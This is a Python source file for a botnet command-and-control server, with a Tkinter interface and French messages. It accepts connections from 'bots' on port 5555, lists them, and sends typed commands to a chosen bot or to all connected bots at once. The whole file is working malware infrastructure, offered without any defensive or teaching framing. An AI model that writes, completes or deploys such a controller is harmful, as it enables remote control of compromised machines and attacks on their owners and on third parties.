import socket
import threading
import tkinter as tk
from tkinter import messagebox

class BotnetServer:
    def __init__(self, host="0.0.0.0", port=5555):
        self.bots = []
        self.server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.server.bind((host, port))
        self.server.listen(10)
        print(f"[*] Serveur démarré sur {host}:{port}, en attente de connexions...")
        
        self.root = tk.Tk()
        self.root.title("Botnet Server")
        self.root.geometry("500x400")

        self.bots_listbox = tk.Listbox(self.root, height=10, width=50)
        self.bots_listbox.pack(pady=10)

        self.command_entry = tk.Entry(self.root, width=40)
        self.command_entry.pack(pady=10)

        self.send_command_button = tk.Button(self.root, text="Envoyer Commande", command=self.send_command_to_selected_bot)
        self.send_command_button.pack(pady=5)

        self.send_all_button = tk.Button(self.root, text="Envoyer à Tous les Bots", command=self.send_command_to_all)
        self.send_all_button.pack(pady=5)

        threading.Thread(target=self.accept_bots, daemon=True).start()

    def accept_bots(self):
        while True:
            bot, addr = self.server.accept()
            self.bots.append((bot, addr))
            print(f"[+] Bot connecté depuis {addr}")
            self.update_bots_list()

    def update_bots_list(self):
        self.bots_listbox.delete(0, tk.END)
        for idx, (bot, addr) in enumerate(self.bots):
            self.bots_listbox.insert(tk.END, f"Bot {idx}: {addr}")

    def send_command_to_selected_bot(self):
        selected_index = self.bots_listbox.curselection()
        if not selected_index:
            messagebox.showerror("Erreur", "Aucun bot sélectionné.")
            return

        bot_index = selected_index[0]
        command = self.command_entry.get()
        if command:
            bot = self.bots[bot_index][0]
            bot.send(command.encode())
            print(f"[→] Commande envoyée au bot {bot_index}: {command}")
            self.command_entry.delete(0, tk.END)
        else:
            messagebox.showerror("Erreur", "Aucune commande entrée.")

    def send_command_to_all(self):
        command = self.command_entry.get()
        if command:
            for bot, addr in self.bots:
                bot.send(command.encode())
                print(f"[→] Commande envoyée à tous les bots: {command}")
            self.command_entry.delete(0, tk.END)
        else:
            messagebox.showerror("Erreur", "Aucune commande entrée.")

    def start_gui(self):
        self.root.mainloop()

botnet_server = BotnetServer()
botnet_server.start_gui()
